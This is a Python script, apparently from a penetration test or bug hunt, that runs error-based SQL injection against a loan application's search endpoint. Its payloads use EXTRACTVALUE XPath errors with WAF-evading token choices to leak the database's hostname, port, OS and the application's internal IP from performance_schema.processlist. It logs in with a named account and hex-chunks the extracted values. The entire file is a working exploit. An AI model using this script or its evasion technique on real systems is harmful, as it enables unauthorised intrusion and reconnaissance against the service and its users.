#!/usr/bin/env python3
"""Leak the loan app's INTERNAL IP via error-based SQLi, using only WAF-allowed tokens.
WAF blocks user()/current_user()/information_schema; performance_schema.processlist.host is allowed
and holds the address the DB sees the application connecting from = the app's internal IP.
Auth: sarthi.darji8 (real account). Target s15 (demo/synthetic)."""
import subprocess, json, urllib.parse, re, time
IP="203.0.113.10"; H="s15.loan.flexicred.world"; JAR="/tmp/ip.jar"; SENT="3c4e554c4c3e"
def curl(a,t=25):
    try: return subprocess.run(a,capture_output=True,text=True,timeout=t).stdout
    except: return ""
def login():
    curl(["curl","-sk","-m","20","-c",JAR,"--resolve",f"{H}:443:{IP}","-H","content-type: application/json",
          "-d",json.dumps({"username":"sarthi.darji8","password":"REDACTED_PASSWORD","admin":False}),f"https://{H}/api/auth/login"])
def leak(expr):
    time.sleep(0.8)
    out=curl(["curl","-sk","-m","20","--path-as-is","--resolve",f"{H}:443:{IP}","-b",JAR,"-o","-","-w","\n%{http_code}",
              f"https://{H}/api/requests/search?q="+urllib.parse.quote(f"x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,{expr})))#",safe='')])
    body,_,code=out.rpartition("\n")
    if code.strip()=="403": return ("WAF",None)
    m=re.search(r"XPATH syntax error: '~?([^']*)'",body)
    return ("LEAK",m.group(1)) if m else (code.strip(),None)
def cell(expr):
    out="";off=0;CH=24
    while True:
        t,v=leak(f"(SELECT SUBSTRING(HEX(IFNULL(({expr}),0x{SENT})),{off+1},{CH}))")
        if t!="LEAK": return f"[{t}]"
        h=v.replace("~","")
        if not h: break
        out+=h
        if len(h)<CH: break
        off+=CH
    try: s=bytes.fromhex(out).decode("utf-8","replace")
    except: return "[HEXERR]"
    return None if s=="<NULL>" else s

login()
print("=== app/DB environment (WAF-safe error-based) ===")
for lbl,e in [("DB @@hostname","@@hostname"),("DB @@port","@@port"),
              ("@@version_compile_os","@@version_compile_os"),
              ("@@version_compile_machine","@@version_compile_machine")]:
    print(f"  {lbl:26} -> {leak(e)[1]}")

print("\n=== INTERNAL IP leak — app connection as seen by the DB ===")
print("  processlist.host (this conn):",
      cell("SELECT host FROM performance_schema.processlist WHERE id=connection_id() LIMIT 1"))
print("  all distinct hosts         :",
      cell("SELECT GROUP_CONCAT(DISTINCT host) FROM performance_schema.processlist"))
print("  @@hostname (full)          :", cell("SELECT @@hostname"))
